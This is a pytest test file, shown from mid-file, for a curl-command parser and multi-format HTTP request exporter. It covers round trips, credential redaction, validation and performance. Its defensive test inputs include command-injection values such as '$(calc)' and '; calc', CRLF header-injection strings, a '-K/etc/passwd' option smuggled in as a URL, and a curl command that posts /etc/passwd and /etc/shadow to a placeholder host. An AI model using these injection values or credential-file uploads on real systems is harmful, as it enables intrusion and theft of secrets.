    for bad in ("tab\there", "cr\r\nlf", "esc\x1b", "nul\x00"):
        with pytest.raises(CurlExportError):
            to_curl(req("POST", "https://e.com/", {}, bad), shell="cmd")
    with pytest.raises(CurlExportError):
        to_curl(req("POST", "https://e.com/", {}, "A" * 9000), shell="cmd")


@pytest.mark.parametrize("value", [
    NASTY,
    "it's \u2018smart\u2019 \u201aq\u201b and \u201cdouble\u201d \u201e",
    "line1\nline2\r\n\ttabbed $var `tick` \"dq\" \u201csmart\u201d 'sq' \\",
    "", "'", "''", '"', "`", "$", "$(calc)", "; calc", "trailing\\", "a\x00b\x07\x08\x0b\x0c",
])
def test_powershell_export_passes_values_unchanged(value):
    header = " ".join(value.replace("\x00", " ").replace("\r", " ").replace("\n", " ").split(" ")).strip(" \t")
    body = value.replace("\x00", "")
    request = req("POST", "https://e.com/a?x=1&y='2'", {"X-V": header, "Content-Type": "text/plain"}, body)
    for multiline in (True, False):
        command = to_curl(request, shell="powershell", multiline=multiline)
        expected = ["curl.exe", "https://e.com/a?x=1&y='2'", "-H", "X-V: " + header if header else "X-V;",
                    "-H", "Content-Type: text/plain", "--data-raw", body]
        assert ref_ps_argv(command) == expected
        assert all(line == line.rstrip() for line in command.split("\n"))
        parsed = parse_curl(command)
        assert parsed.dialect == "powershell" and parsed.body == body and parsed.warnings == ()


def test_powershell_export_layout_and_limits():
    out = to_curl(req("POST", "https://e.com/", {"X-A": "it's"}, "a\nb"), shell="powershell")
    assert out == (
        "curl.exe 'https://e.com/' `\n"
        "  -H 'X-A: it''s' `\n"
        "  -H 'Content-Type:' `\n"
        '  --data-raw "a`nb"'
    )
    for bad in ("esc\x1b[0m", "soh\x01", "nul\x00"):
        with pytest.raises(CurlExportError):
            to_curl(req("POST", "https://e.com/", {}, bad), shell="powershell")


def test_binary_body_export():
    binary = b"\xff\xfe\x00"[:2] + b" data 'q'"
    out = to_curl(req("POST", "https://e.com/", {"Content-Type": "application/octet-stream"}, binary))
    assert "\\xff\\xfe" in out and parse_curl(out).body == binary
    for shell in ("cmd", "powershell"):
        with pytest.raises(CurlExportError):
            to_curl({"method": "POST", "url": "https://e.com/", "body": binary}, shell=shell)
    with pytest.raises(CurlExportError):
        to_curl({"method": "POST", "url": "https://e.com/", "body": b"a\x00b"})
    # Bytes that are valid UTF-8 are treated as text everywhere.
    assert parse_curl(to_curl({"url": "https://e.com/", "body": "h\u00e9".encode()}, shell="cmd")).body == "h\u00e9"


# --------------------------------------------------------------------------- #
# Round trips: parse(to_curl(x)) == x
# --------------------------------------------------------------------------- #

ROUND_TRIPS = {
    "get": req(),
    "query": req("GET", "https://example.com/search?q=a%20b&lang=ar&x='y'&z=%2F", {"Accept": "*/*"}),
    "json-post": req("POST", "https://example.com/api", {"Content-Type": "application/json", "Accept": "application/json"},
                     '{"name":"it\'s \\"quoted\\"","n":1,"path":"C:\\\\dir\\\\"}'),
    "form-post": req("POST", "https://example.com/login", {"Content-Type": "application/x-www-form-urlencoded"},
                     "user=a%40b.c&next=%2Fhome&x=two+words"),
    "no-content-type": req("POST", "https://example.com/raw", {}, "raw text body"),
    "empty-body": req("POST", "https://example.com/e", {"Content-Type": "text/plain"}, ""),
    "empty-header": req("GET", "https://example.com/", {"X-Empty": "", "X-After": "1"}),
    "head": req("HEAD", "https://example.com/h"),
    "head-with-body": req("HEAD", "https://example.com/h", {"Content-Type": "text/plain"}, "x"),
    "delete-auth": req("DELETE", "https://example.com/items/7", {"Authorization": "Bearer " + TOKEN}),
    "put": req("PUT", "https://example.com/items/7", {"Content-Type": "text/plain", "If-Match": '"abc"'}, "new value"),
    "get-with-body": req("GET", "https://example.com/search", {"Content-Type": "application/json"}, '{"q":1}'),
    "post-without-body": req("POST", "https://example.com/trigger"),
    "custom-method": req("PROPFIND", "https://example.com/dav/", {"Depth": "1"}),
    "token-method": req("M-SEARCH", "https://example.com/"),
    "lowercase-method": req("get", "https://example.com/"),
    "metacharacters": req("POST", "https://example.com/m", {"X-Meta": NASTY, "Content-Type": "text/plain"}, NASTY),
    "percent-caret": req("GET", "https://example.com/?p=100%25&q=%PATH%", {"X-P": "100%PATH% ^ %TEMP% ^^ !VAR! %"}),
    "backslashes": req("POST", "https://example.com/b", {"X-B": 'a\\ b\\\\ c\\" d\\\\" e\\', "Content-Type": "text/plain"},
                       'C:\\dir\\ "q" \\"x\\" \\\\"y\\\\" tail\\\\'),
    "only-quotes": req("POST", "https://example.com/q", {"Content-Type": "text/plain"}, '"\'""\'\''),
    "unicode": req("POST", "https://example.com/\u0645\u0631\u062d\u0628\u0627?q=\u00e9", {"X-U": "\u0645\u0631\u062d\u0628\u0627 \u00e9 \u65e5\u672c\u8a9e \U00010348", "Content-Type": "text/plain; charset=utf-8"},
                   "\u0645\u0631\u062d\u0628\u0627 \u0628\u0627\u0644\u0639\u0627\u0644\u0645 \u00e9 \u65e5\u672c\u8a9e \U00010348"),
    "smart-quotes": req("POST", "https://example.com/s", {"X-S": "\u2018a\u2019 \u201cb\u201d", "Content-Type": "text/plain"},
                        "it\u2019s \u2018a\u2019 \u201cb\u201d \u201a\u201b\u201e ''\u2019"),
    "multiline-body": req("POST", "https://example.com/n", {"Content-Type": "text/plain"}, "line1\nline2\n\nline4\n"),
    "body-looks-like-options": req("POST", "https://example.com/o", {"Content-Type": "text/plain"}, "@file -d --data-raw =x"),
    "cookie": req("GET", "https://example.com/c", {"Cookie": "sid=" + SESSION + "; theme=dark", "User-Agent": "Agent/1.0 (X11; \"q\")"}),
    "url-credentials": req("GET", "https://user:" + PASSWORD + "@example.com/private"),
    "header-punctuation": req("GET", "https://example.com/", {"X-C": "a:b;c=d; e", "Referer": "https://e.example/?a=1&b=2#f", "X-Eq": "=starts", "X-At": "@file"}),
    "long-body": req("POST", "https://example.com/l", {"Content-Type": "application/x-www-form-urlencoded"}, "x=" + "Ab1%2F" * 800),
    "many-headers": req("GET", "https://example.com/", {f"X-H{i}": f"v {i} 'q' \"d\"" for i in range(40)}),
}
BASH_ONLY = {
    "control-chars": req("POST", "https://example.com/x", {"Content-Type": "text/plain"}, "a\tb\r\nc \x01\x1b[31m \x7f bang! \u202e"),
}
BASH_AND_POWERSHELL = {
    "tabs-and-crlf": req("POST", "https://example.com/t", {"Content-Type": "text/plain"}, "a\tb\r\nc $v `t` \"d\" 's' \u201cq\u201d"),
}


def _round_trip_cases():
    for name, request in ROUND_TRIPS.items():
        for shell in SHELLS:
            yield pytest.param(request, shell, id=f"{shell}-{name}")
    for name, request in BASH_AND_POWERSHELL.items():
        for shell in ("bash", "powershell"):
            yield pytest.param(request, shell, id=f"{shell}-{name}")
    for name, request in BASH_ONLY.items():
        yield pytest.param(request, "bash", id=f"bash-{name}")


@pytest.mark.parametrize("request_, shell", list(_round_trip_cases()))
def test_round_trip_parse_of_export_equals_the_request(request_, shell):
    for multiline in (True, False):
        command = to_curl(request_, shell=shell, multiline=multiline)
        parsed = parse_curl(command)                  # dialect is detected, not given
        assert parsed.dialect == shell
        assert parsed.to_request() == request_
        assert parsed.warnings == ()
        assert parse_curl(command, shell=shell).to_request() == request_
        # Exporting the parsed command again is a fixed point.
        assert to_curl(parsed, shell=shell, multiline=multiline) == command


def test_round_trip_keeps_duplicate_headers_from_pairs():
    pairs = [("X-Dup", "1"), ("Accept", "a/b"), ("X-Dup", "2")]
    for shell in SHELLS:
        parsed = parse_curl(to_curl({"method": "GET", "url": "https://e.com/", "headers": pairs}, shell=shell))
        assert list(parsed.headers) == pairs


def test_cross_shell_exports_describe_the_same_request():
    request = ROUND_TRIPS["metacharacters"]
    dumps = []
    for shell in SHELLS:
        dump = parse_curl(to_curl(request, shell=shell)).to_dict(redact=False)
        dump.pop("dialect")
        dumps.append(dump)
    assert dumps[0] == dumps[1] == dumps[2]


# --------------------------------------------------------------------------- #
# Exporters: redaction
# --------------------------------------------------------------------------- #

SECRET_REQUEST = req(
    "POST",
    f"https://admin:{PASSWORD}@example.com/api?access_token={TOKEN}&page=2&key={API_KEY}#id_token={TOKEN}",
    {
        "Authorization": "Bearer " + TOKEN,
        "Cookie": f"sid={SESSION}; theme=dark",
        "X-Api-Key": API_KEY,
        "X-CSRF-Token": TOKEN,
        "Proxy-Authorization": "Basic " + base64.b64encode(f"u:{PASSWORD}".encode()).decode(),
        "Content-Type": "application/json",
        "Accept": "application/json",
    },
    json.dumps({"user": "ada", "password": PASSWORD, "nested": {"refresh_token": TOKEN, "n": 1}}),
)
SECRETS = (TOKEN, PASSWORD, SESSION, API_KEY, base64.b64encode(f"u:{PASSWORD}".encode()).decode())
EXPORTERS = {
    "curl-bash": lambda r, **k: to_curl(r, shell="bash", **k),
    "curl-cmd": lambda r, **k: to_curl(r, shell="cmd", **k),
    "curl-powershell": lambda r, **k: to_curl(r, shell="powershell", **k),
    "requests": to_python_requests,
    "httpie": to_httpie,
    "fetch": to_fetch_js,
    "raw": to_raw_http,
    "iwr": to_powershell_iwr,
}


@pytest.mark.parametrize("name", sorted(EXPORTERS))
def test_redact_removes_every_secret_from_every_exporter(name):
    export = EXPORTERS[name]
    clear = export(SECRET_REQUEST)
    assert TOKEN in clear and PASSWORD in clear          # the unredacted export is faithful
    hidden = export(SECRET_REQUEST, redact=True)
    for secret in SECRETS:
        assert secret not in hidden
    for marker in ("REDACTED_AUTHORIZATION", "REDACTED_COOKIE", "REDACTED_X_API_KEY", "REDACTED_X_CSRF_TOKEN",
                   "REDACTED_PROXY_AUTHORIZATION", "REDACTED_ACCESS_TOKEN", "REDACTED_PASSWORD",
                   "REDACTED_REFRESH_TOKEN", "REDACTED_KEY"):
        assert marker in hidden
    assert "theme" in hidden and "page=2" in hidden and "ada" in hidden and "application/json" in hidden


def test_redacted_bash_export_is_exact():
    out = to_curl(req("GET", f"https://u:{PASSWORD}@e.com/x?token={TOKEN}&q=1", {
        "Authorization": "Bearer " + TOKEN, "Cookie": f"sid={SESSION}; bare", "Accept": "*/*",
        "X-Auth": "custom " + TOKEN,
    }), redact=True)
    assert out == (
        "curl 'https://<REDACTED_URL_CREDENTIALS>@e.com/x?token=<REDACTED_TOKEN>&q=1' \\\n"
        "  -H 'Authorization: Bearer <REDACTED_AUTHORIZATION>' \\\n"
        "  -H 'Cookie: sid=<REDACTED_COOKIE>; <REDACTED_COOKIE>' \\\n"
        "  -H 'Accept: */*' \\\n"
        "  -H 'X-Auth: <REDACTED_X_AUTH>'"
    )
    parsed = parse_curl(out)
    assert parsed.headers[0] == ("Authorization", "Bearer <REDACTED_AUTHORIZATION>")
    # Credentials are found in a URL without a scheme too.
    bare = to_curl({"url": f"ada:{PASSWORD}@e.com/x?sig={TOKEN}"}, redact=True)
    assert bare == "curl '<REDACTED_URL_CREDENTIALS>@e.com/x?sig=<REDACTED_SIG>'"


def test_redact_form_body_and_leaves_other_bodies_alone():
    form = req("POST", "https://e.com/login", {"Content-Type": "application/x-www-form-urlencoded"},
               f"user=ada&password={PASSWORD}&csrf_token={TOKEN}&remember=1")
    out = to_curl(form, redact=True)
    assert PASSWORD not in out and TOKEN not in out
    assert "user=ada&password=<REDACTED_PASSWORD>&csrf_token=<REDACTED_CSRF_TOKEN>&remember=1" in out
    plain = req("POST", "https://e.com/", {"Content-Type": "application/json"}, '{ "a" : 1,  "b": [true, null] }')
    assert '{ "a" : 1,  "b": [true, null] }' in to_curl(plain, redact=True)
    broken = req("POST", "https://e.com/", {"Content-Type": "application/json"}, '{"password": ' + "[" * 5000)
    assert "[[[[" in to_curl(broken, redact=True)


def test_to_dict_redacts_by_default_and_is_json_serialisable():
    p = parse_curl(
        f"curl 'https://u:{PASSWORD}@e.com/a?api_key={API_KEY}' -H 'Authorization: Bearer {TOKEN}' "
        f"-b 'sid={SESSION}' -x 'http://pu:{PASSWORD}@proxy:8080' -F 'password={PASSWORD}' -F 'name=ada' "
        f"-d 'token={TOKEN}&a=1'"
    )
    dump = p.to_dict()
    text = json.dumps(dump)
    for secret in (TOKEN, PASSWORD, SESSION, API_KEY):
        assert secret not in text
    assert dump["headers"][0][0] == "Authorization" and dump["headers"][0][1].startswith("Bearer ")
    assert "redacted" in dump["headers"][0][1]
    assert dump["cookies"][0][0] == "sid" and dump["form"][1] == {
        "name": "name", "value": "ada", "file": None, "upload": False, "content_type": "", "filename": ""}
    assert dump["url"] == "https://<REDACTED_URL_CREDENTIALS>@e.com/a?api_key=<REDACTED_API_KEY>"
    assert dump["flags"]["proxy"] == "http://<REDACTED_URL_CREDENTIALS>@proxy:8080"
    assert dump["body"] == "token=<REDACTED_TOKEN>&a=1" and dump["body_kind"] in BODY_KINDS
    raw = json.dumps(p.to_dict(redact=False))
    assert TOKEN in raw and SESSION in raw and API_KEY in raw
    for secret in (TOKEN, PASSWORD, SESSION, API_KEY):
        assert secret not in repr(p)


# --------------------------------------------------------------------------- #
# Exporters: other formats
# --------------------------------------------------------------------------- #

def _python_call(source):
    """The positional and keyword arguments of the requests.request(...) call."""
    tree = ast.parse(source)
    call = next(n for n in ast.walk(tree) if isinstance(n, ast.Call) and getattr(n.func, "attr", "") == "request")
    args = [ast.literal_eval(a) for a in call.args]
    kwargs = {}
    for kw in call.keywords:
        node = kw.value
        if isinstance(node, ast.Call):                # "text".encode("utf-8")
            kwargs[kw.arg] = ast.literal_eval(node.func.value).encode(ast.literal_eval(node.args[0]))
        else:
            kwargs[kw.arg] = ast.literal_eval(node)
    return args, kwargs


def test_python_requests_export_is_valid_python_with_exact_values():
    body = NASTY + "\n\u202e\x00\x1b end"
    source = to_python_requests(req("PATCH", "https://e.com/p?x='1'", {"X-N": NASTY, "Content-Type": "text/plain"}, body))
    args, kwargs = _python_call(source)
    assert args == ["PATCH", "https://e.com/p?x='1'"]
    assert kwargs["headers"] == {"X-N": NASTY, "Content-Type": "text/plain"}
    assert kwargs["data"] == body.encode("utf-8") and kwargs["allow_redirects"] is False
    assert source.isprintable() or all(c.isprintable() or c == "\n" for c in source)
    args, kwargs = _python_call(to_python_requests(req("POST", "https://e.com/", {}, "ascii 'q'")))
    assert kwargs["data"] == "ascii 'q'" and "headers" not in kwargs
    args, kwargs = _python_call(to_python_requests({"method": "POST", "url": "https://e.com/", "body": b"\xff\x00"}))
    assert kwargs["data"] == b"\xff\x00"
    assert "data" not in _python_call(to_python_requests(req()))[1]


def test_httpie_export_round_trips_through_shlex():
    out = to_httpie(req("POST", "https://e.com/a?x=1", {"X-N": NASTY, "X-Eq": "=v", "X-Empty": "", "Accept": "*/*"}, NASTY))
    argv = shlex.split(out.replace(" \\\n  ", " "))
    assert argv == ["http", "POST", "https://e.com/a?x=1", "X-N:" + NASTY, "X-Eq: =v", "X-Empty;", "Accept:*/*",
                    "Content-Type:", "--raw", NASTY]
    assert shlex.split(to_httpie(req(), multiline=False)) == ["http", "GET", "https://example.com/"]
    with pytest.raises(CurlExportError):
        to_httpie({"url": "https://e.com/", "body": b"\xff"})
    with pytest.raises(CurlExportError):
        to_httpie(req("M-SEARCH", "https://e.com/"))


def test_fetch_export_is_json_compatible_and_escapes_markup():
    body = NASTY + "\n</script> \u2028 \u202e"
    out = to_fetch_js(req("POST", "https://e.com/f?x=<1>", {"X-N": NASTY, "Content-Type": "text/plain"}, body))
    assert out.startswith("fetch(") and out.endswith(");\n")
    url, options = json.loads("[" + out[len("fetch("):-3] + "]")
    assert url == "https://e.com/f?x=<1>"
    assert options == {"method": "POST", "headers": {"X-N": NASTY, "Content-Type": "text/plain"},
                       "body": body, "redirect": "manual"}
    assert "</script>" not in out and "\u2028" not in out and "\u202e" not in out
    dup = to_fetch_js({"url": "https://e.com/", "headers": [("A", "1"), ("a", "2")]})
    assert json.loads("[" + dup[len("fetch("):-3] + "]")[1]["headers"] == [["A", "1"], ["a", "2"]]
    assert "Uint8Array.from(atob(" in to_fetch_js({"url": "https://e.com/", "method": "POST", "body": b"\xff\xfe"})


def test_raw_http_export():
    out = to_raw_http(req("POST", "https://example.com:8443/a/b?x=1&y=2#frag", {"Accept": "*/*", "X-Empty": ""}, "h\u00e9llo"))
    assert out == (
        "POST /a/b?x=1&y=2 HTTP/1.1\r\n"
        "Host: example.com:8443\r\n"
        "Accept: */*\r\n"
        "X-Empty:\r\n"
        "Content-Length: 6\r\n"
        "\r\n"
        "h\u00e9llo"
    )
    out = to_raw_http(req("GET", "https://example.com", {"host": "other.example", "Content-Length": "0"}), http_version="HTTP/1.0")
    assert out == "GET / HTTP/1.0\r\nhost: other.example\r\nContent-Length: 0\r\n\r\n"
    out = to_raw_http(req("GET", f"http://ada:{PASSWORD}@example.com/x"))
    assert "Host: example.com\r\n" in out
    assert "Authorization: Basic " + base64.b64encode(f"ada:{PASSWORD}".encode()).decode() in out
    hidden = to_raw_http(req("GET", f"http://ada:{PASSWORD}@example.com/x"), redact=True)
    assert "Authorization: Basic <REDACTED_AUTHORIZATION>\r\n" in hidden and PASSWORD not in hidden
    assert to_raw_http(req("GET", "example.com/p")).startswith("GET /p HTTP/1.1\r\nHost: example.com\r\n")


@pytest.mark.parametrize("request_, kwargs", [
    (req("GET", "ftp://example.com/x"), {}),
    (req("GET", "https:///nohost"), {}),
    (req("GET", "https://[bad/"), {}),
    (req("GET", "https://e.com/"), {"http_version": "HTTP/2"}),
    ({"method": "POST", "url": "https://e.com/", "body": b"\xff"}, {}),
])
def test_raw_http_export_errors(request_, kwargs):
    with pytest.raises(CurlExportError):
        to_raw_http(request_, **kwargs)


def test_powershell_iwr_export():
    out = to_powershell_iwr(req("POST", "https://e.com/a?x=1", {
        "Accept": "*/*", "Content-Type": "application/json", "User-Agent": "it's UA", "Host": "e.com",
        "Content-Length": "9", "X-N": NASTY,
    }, '{"k": 1}'))
    assert out == (
        "Invoke-WebRequest -UseBasicParsing -Uri 'https://e.com/a?x=1' `\n"
        "  -Method Post `\n"
        "  -Headers @{\n"
        "    'Accept' = '*/*'\n"
        "    'X-N' = " + "'" + NASTY.replace("'", "''") + "'" + "\n"
        "  } `\n"
        "  -ContentType 'application/json' `\n"
        "  -UserAgent 'it''s UA' `\n"
        "  -Body '{\"k\": 1}' `\n"
        "  -MaximumRedirection 0"
    )
    one = to_powershell_iwr(req("PROPFIND", "https://e.com/", {"A": "1", "a": "2", "Host": "vhost.example"}), multiline=False)
    assert one == ("Invoke-WebRequest -UseBasicParsing -Uri 'https://e.com/' -CustomMethod 'PROPFIND' "
                   "-Headers @{ 'A' = '1, 2'; 'Host' = 'vhost.example' } -MaximumRedirection 0")
    utf8 = to_powershell_iwr(req("PUT", "https://e.com/", {}, "h\u00e9 'q'"))
    assert "-Body ([System.Text.Encoding]::UTF8.GetBytes('h\u00e9 ''q'''))" in utf8
    binary = to_powershell_iwr({"method": "POST", "url": "https://e.com/", "body": b"\xff\x00"})
    assert "-Body ([System.Convert]::FromBase64String('/wA='))" in binary
    multi = to_powershell_iwr(req("POST", "https://e.com/", {}, "a\nb $x `t \"q\""))
    assert '-Body "a`nb `$x ``t `"q`""' in multi


# --------------------------------------------------------------------------- #
# Exporters: input validation
# --------------------------------------------------------------------------- #

@pytest.mark.parametrize("bad", [
    {"method": "GET"},
    {"method": "GET", "url": ""},
    {"method": "GET", "url": 42},
    {"method": "GET", "url": "https://e.com/a b"},
    {"method": "GET", "url": "https://e.com/\r\nX: 1"},
    {"method": "GET", "url": "-K/etc/passwd"},
    {"method": "GET", "url": "https://e.com/" + "a" * 70_000},
    {"method": "GET /x HTTP/1.1\r\nEvil: 1", "url": "https://e.com/"},
    {"method": "G ET", "url": "https://e.com/"},
    {"method": 7, "url": "https://e.com/"},
    {"url": "https://e.com/", "headers": {"Bad Name": "1"}},
    {"url": "https://e.com/", "headers": {"X: y": "1"}},
    {"url": "https://e.com/", "headers": {"": "1"}},
    {"url": "https://e.com/", "headers": {"X": "a\r\nInjected: 1"}},
    {"url": "https://e.com/", "headers": {"X": "a\nb"}},
    {"url": "https://e.com/", "headers": {"X": "nul\x00"}},
    {"url": "https://e.com/", "headers": {"X": None}},
    {"url": "https://e.com/", "headers": {"X": ["a", "b"]}},
    {"url": "https://e.com/", "headers": [("only-one",)]},
    {"url": "https://e.com/", "headers": 5},
    {"url": "https://e.com/", "headers": [(f"H{i}", "v") for i in range(600)]},
    {"url": "https://e.com/", "body": 12},
    {"url": "https://e.com/", "body": {"a": 1}},
    {"url": "https://e.com/", "body": "lone \ud800 surrogate"},
    None,
    "curl https://e.com/",
])
def test_exporters_reject_requests_they_cannot_represent(bad):
    for export in EXPORTERS.values():
        with pytest.raises(CurlExportError):
            export(bad)


def test_exporter_edge_inputs():
    with pytest.raises(CurlExportError):
        to_curl(req(), shell="fish")
    # Objects with attributes, mappings, pair lists and numeric header values are accepted.
    class Plain:
        method, url, headers, body = "POST", "https://e.com/", [("X-N", 5)], bytearray(b"ok")
    assert parse_curl(to_curl(Plain())).headers[0] == ("X-N", "5")
    assert to_curl({"url": "https://e.com/"}) == "curl 'https://e.com/'"
    assert to_curl({"url": "https://e.com/", "method": None, "headers": None}) == "curl 'https://e.com/'"
    # A parsed command whose body lives in files or form fields cannot be exported silently.
    for command in ("curl https://e.com -F a=b", "curl https://e.com -d @f", "curl -T f https://e.com"):
        with pytest.raises(CurlExportError):
            to_curl(parse_curl(command))
    parsed = parse_curl("curl https://e.com -u a:b -A UA -d x=1 -k")
    again = parse_curl(to_curl(parsed))
    assert again.headers == parsed.headers and again.body == "x=1" and again.insecure is False


# --------------------------------------------------------------------------- #
# Purity, determinism, performance
# --------------------------------------------------------------------------- #

def test_file_references_are_recorded_and_never_opened(monkeypatch):
    def refuse(*args, **kwargs):
        raise AssertionError("the module touched the outside world")

    command = (
        "curl https://e.com/up -d @/etc/passwd --data-binary @/etc/shadow -F 'f=@/etc/hosts' -F 'g=</etc/group' "
        "-b /tmp/cookies.txt -H @/tmp/headers.txt -K /tmp/curlrc -o /tmp/out -c /tmp/jar --cacert /tmp/ca.pem "
        "-T /tmp/upload -x http://127.0.0.1:9 --netrc-file /tmp/netrc --data-urlencode 'n@/tmp/enc'"
    )
    with monkeypatch.context() as patch:
        patch.setattr(builtins, "open", refuse)
        patch.setattr(os, "open", refuse)
        patch.setattr(os, "system", refuse)
        patch.setattr(subprocess, "Popen", refuse)
        patch.setattr(socket, "socket", refuse)
        patch.setattr(socket, "create_connection", refuse)
        patch.setattr(socket, "getaddrinfo", refuse)
        parsed = parse_curl(command)
        dump = parsed.to_dict()
        for export in EXPORTERS.values():
            export(SECRET_REQUEST, redact=True)
    assert [(f.option, f.path) for f in parsed.file_refs] == [
        ("--data", "/etc/passwd"), ("--data-binary", "/etc/shadow"), ("--form", "/etc/hosts"), ("--form", "/etc/group"),
        ("--cookie", "/tmp/cookies.txt"), ("--header", "/tmp/headers.txt"), ("--upload-file", "/tmp/upload"),
        ("--data-urlencode", "/tmp/enc"),
    ]
    assert parsed.proxy == "http://127.0.0.1:9" and dump["cookie_file"] == "/tmp/cookies.txt"
    assert parsed.body is None


def test_module_is_pure_standard_library_without_io_or_eval():
    tree = ast.parse(inspect.getsource(rc))
    imported = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            imported |= {alias.name.split(".")[0] for alias in node.names}
        elif isinstance(node, ast.ImportFrom) and node.level == 0:
            imported.add(node.module.split(".")[0])
    assert imported <= {"__future__", "base64", "json", "re", "shlex", "dataclasses", "typing", "urllib"}
    names = {node.id for node in ast.walk(tree) if isinstance(node, ast.Name)}
    assert not names & {"open", "eval", "exec", "compile", "__import__", "input"}
    assert set(rc.__all__) <= set(dir(rc)) and "parse_curl" in rc.__all__


def test_output_is_deterministic():
    command = to_curl(SECRET_REQUEST)
    first = parse_curl(command + " --max-time 5 --bogus -q $X")
    second = parse_curl(command + " --max-time 5 --bogus -q $X")
    assert first.to_dict() == second.to_dict() and first.warnings == second.warnings
    assert json.dumps(first.to_dict(), sort_keys=True) == json.dumps(second.to_dict(), sort_keys=True)
    for export in EXPORTERS.values():
        assert export(SECRET_REQUEST) == export(SECRET_REQUEST)
        assert export(SECRET_REQUEST, redact=True) == export(SECRET_REQUEST, redact=True)


def test_warnings_are_bounded_and_deduplicated():
    command = "curl https://e.com " + " ".join(f"--unknown-{i}" for i in range(300)) + " --same --same --same"
    p = parse_curl(command)
    assert len(p.warnings) <= rc.MAX_WARNINGS + 1
    p = parse_curl('curl https://e.com --same --same --same -d "$A $B"')
    assert len(p.warnings) == 2 and p.body == "$A $B"


N = 1_000_000
HOSTILE = {
    "plain-word": "curl " + "a" * N,
    "single-quoted": "curl '" + "a" * N + "'",
    "backslash-escapes": "curl " + "\\a" * (N // 2),
    "ansi-c-escapes": "curl $'" + "\\x41" * (N // 4) + "'",
    "double-quoted-backslashes": 'curl "' + "\\\\" * (N // 2) + '"',
    "double-quoted-dollars": 'curl "' + "$a" * (N // 2) + '"',
    "empty-quotes": "curl x" + "''" * (N // 2),
    "unterminated-quote": "curl '" + "\\" * N,
    "many-words": "curl " + "a " * (N // 2),
    "flag-cluster": "curl -" + "s" * N,
    "operators": "curl " + ";" * N,
    "blank-lines": "curl http://x" + "\n" * N,
    "spaces": "curl" + " " * N + "http://x",
    "cmd-carets": 'curl ^"' + "^a" * (N // 2) + '^"',
    "cmd-backslashes": 'curl ^"' + "\\" * N + 'x^"',
    "cmd-escaped-quotes": 'curl ^"' + '\\^"' * (N // 3) + '^"',
    "cmd-percent": 'curl ^"' + "%a" * (N // 2) + '^"',
    "powershell-doubled-quotes": "curl.exe '" + "''" * (N // 2) + "'",
    "powershell-backticks": "curl.exe 'x' " + "`a" * (N // 2),
    "url-braces": "curl 'http://x/" + "{" * N + "'",
    "header-colons": "curl http://x -H 'a: " + "b:" * (N // 2) + "'",
    "cookie-semicolons": "curl http://x -b 'a=1;" + ";" * N + "'",
    "form-semicolons": "curl http://x -F 'a=" + ";" * N + "'",
    "urlencode": "curl http://x --data-urlencode 'a=" + " \u00e9" * (N // 2) + "'",
    "many-headers": "curl http://x " + "-H 'a: b' " * 4900,
}


@pytest.mark.parametrize("name", sorted(HOSTILE))
def test_one_megabyte_of_hostile_input_is_handled_quickly(name):
    command = HOSTILE[name]
    assert len(command) <= MAX_COMMAND_CHARS
    started = time.perf_counter()
    try:
        parsed = parse_curl(command)
    except CurlParseError:
        parsed = None
    else:
        parsed.to_dict()
        parsed.to_request()
        repr(parsed)
    assert time.perf_counter() - started < 2.0
    if name in ("many-words", "flag-cluster", "operators", "unterminated-quote"):
        assert parsed is None


def test_large_exports_are_fast():
    body = "a'b\"c\\d$e`f\n\t\x01\u00e9%^&!" * 20_000
    request = req("POST", "https://e.com/", {"Content-Type": "application/json"}, body)
    started = time.perf_counter()
    command = to_curl(request)
    assert parse_curl(command).body == body
    for export in (to_python_requests, to_httpie, to_fetch_js, to_raw_http, to_powershell_iwr):
        export(req("POST", "https://e.com/", {"Content-Type": "application/json"}, "[" * 500_000), redact=True)
    with pytest.raises(CurlExportError):
        to_curl(req("POST", "https://e.com/", {}, "\\" * 2_000_000), shell="cmd")
    with pytest.raises(CurlExportError):
        to_curl(req("POST", "https://e.com/", {}, "x" * (rc.MAX_EXPORT_BODY + 1)))
    assert time.perf_counter() - started < 2.0
